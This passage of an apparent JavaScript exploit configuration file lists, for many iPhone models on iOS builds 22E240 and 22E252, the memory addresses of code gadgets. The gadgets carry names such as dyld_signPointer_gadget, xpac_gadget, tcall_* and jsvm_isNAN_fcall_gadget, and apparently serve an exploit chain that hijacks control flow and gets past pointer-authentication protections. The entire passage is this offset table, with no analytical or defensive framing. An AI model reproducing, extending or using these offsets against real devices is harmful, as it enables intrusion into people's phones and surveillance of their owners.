      tcall_RLG: 0x20db52218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261ee098cn,
      fcall_14_args_write_x8: 0x24c76cf7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff38970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone17,2_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda5f24n,
      tcall_RLG: 0x20db52218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261ee098cn,
      fcall_14_args_write_x8: 0x24c76cf7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff38970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone17,3_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb0d2ecn,
      tcall_X0LG: 0x21eda1f24n,
      tcall_RLG: 0x20db4e218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261b3198cn,
      fcall_14_args_write_x8: 0x24c768f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aafd4n,
      transformSurface_gadget: 0x20ff34970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone17,4_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb0d2ecn,
      tcall_X0LG: 0x21eda1f24n,
      tcall_RLG: 0x20db4e218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261b3198cn,
      fcall_14_args_write_x8: 0x24c768f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aafd4n,
      transformSurface_gadget: 0x20ff34970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone17,5_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb052ecn,
      tcall_X0LG: 0x21ed99f24n,
      tcall_RLG: 0x20db46218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x26189b98cn,
      fcall_14_args_write_x8: 0x24c760f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7a2fd4n,
      transformSurface_gadget: 0x20ff2c970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone11,2_4_6_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ecf72ecn,
      tcall_X0LG: 0x21ed72f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260f0198cn,
      fcall_14_args_write_x8: 0x24c44cf7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a994fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone11,8_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ecbf2ecn,
      tcall_X0LG: 0x21ed6ef24n,
      tcall_RLG: 0x20db2e218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260ef098cn,
      fcall_14_args_write_x8: 0x24c414f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a95cfd4n,
      transformSurface_gadget: 0x20ff14970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone12,1_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ecc32ecn,
      tcall_X0LG: 0x21ed72f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260fe298cn,
      fcall_14_args_write_x8: 0x24c460f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a960fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone12,3_5_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ecc32ecn,
      tcall_X0LG: 0x21ed72f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260fe298cn,
      fcall_14_args_write_x8: 0x24c460f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a960fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone12,8_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ebdb2ecn,
      tcall_X0LG: 0x21ed6ef24n,
      tcall_RLG: 0x20db2e218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260f2198cn,
      fcall_14_args_write_x8: 0x24c370f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a878fd4n,
      transformSurface_gadget: 0x20ff14970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone13,1_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eae52ecn,
      tcall_X0LG: 0x21ed85f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26127d98cn,
      fcall_14_args_write_x8: 0x24c633f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a782fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone13,2_3_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eae92ecn,
      tcall_X0LG: 0x21ed89f24n,
      tcall_RLG: 0x20db36218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26161e98cn,
      fcall_14_args_write_x8: 0x24c637f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a786fd4n,
      transformSurface_gadget: 0x20ff1c970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone13,4_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eae92ecn,
      tcall_X0LG: 0x21ed89f24n,
      tcall_RLG: 0x20db36218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26161e98cn,
      fcall_14_args_write_x8: 0x24c637f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a786fd4n,
      transformSurface_gadget: 0x20ff1c970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone14,2_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eabd2ecn,
      tcall_X0LG: 0x21ed8df24n,
      tcall_RLG: 0x20db3a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x2619ec98cn,
      fcall_14_args_write_x8: 0x24c683f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a75afd4n,
      transformSurface_gadget: 0x20ff20970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone14,3_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eabd2ecn,
      tcall_X0LG: 0x21ed8df24n,
      tcall_RLG: 0x20db3a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x2619ec98cn,
      fcall_14_args_write_x8: 0x24c683f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a75afd4n,
      transformSurface_gadget: 0x20ff20970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone14,4_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eab52ecn,
      tcall_X0LG: 0x21ed85f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26164398cn,
      fcall_14_args_write_x8: 0x24c67bf7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a752fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone14,5_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eab52ecn,
      tcall_X0LG: 0x21ed85f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26164398cn,
      fcall_14_args_write_x8: 0x24c67bf7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a752fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone14,6_22E252": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ea312ecn,
      tcall_X0LG: 0x21ed89f24n,
      tcall_RLG: 0x20db36218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x2615f298cn,
      fcall_14_args_write_x8: 0x24c5eff7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a6cefd4n,
      transformSurface_gadget: 0x20ff1c970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone14,7_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eacd2ecn,
      tcall_X0LG: 0x21ed9df24n,
      tcall_RLG: 0x20db4a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261a0398cn,
      fcall_14_args_write_x8: 0x24c693f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a76afd4n,
      transformSurface_gadget: 0x20ff30970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone14,8_22E252": {
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eacd2ecn,
      tcall_X0LG: 0x21ed9df24n,
      tcall_RLG: 0x20db4a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261a0398cn,
      fcall_14_args_write_x8: 0x24c693f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a76afd4n,
      transformSurface_gadget: 0x20ff30970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone15,2_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb0d2ecn,
      tcall_X0LG: 0x21ed9df24n,
      tcall_RLG: 0x20db4a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261df898cn,
      fcall_14_args_write_x8: 0x24c6d4f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aafd4n,
      transformSurface_gadget: 0x20ff30970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone15,3_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb0d2ecn,
      tcall_X0LG: 0x21ed9df24n,
      tcall_RLG: 0x20db4a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261df898cn,
      fcall_14_args_write_x8: 0x24c6d4f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aafd4n,
      transformSurface_gadget: 0x20ff30970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone15,4_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda1f24n,
      tcall_RLG: 0x20db4e218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261a9d98cn,
      fcall_14_args_write_x8: 0x24c6d8f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff34970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone15,5_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda1f24n,
      tcall_RLG: 0x20db4e218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261a9d98cn,
      fcall_14_args_write_x8: 0x24c6d8f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff34970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone16,1_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda5f24n,
      tcall_RLG: 0x20db52218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x2625fc98cn,
      fcall_14_args_write_x8: 0x24ce88f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff38970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone16,2_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda5f24n,
      tcall_RLG: 0x20db52218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x2625fc98cn,
      fcall_14_args_write_x8: 0x24ce88f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff38970n,
      xpac_gadget: 0x1b63da15cn
   },
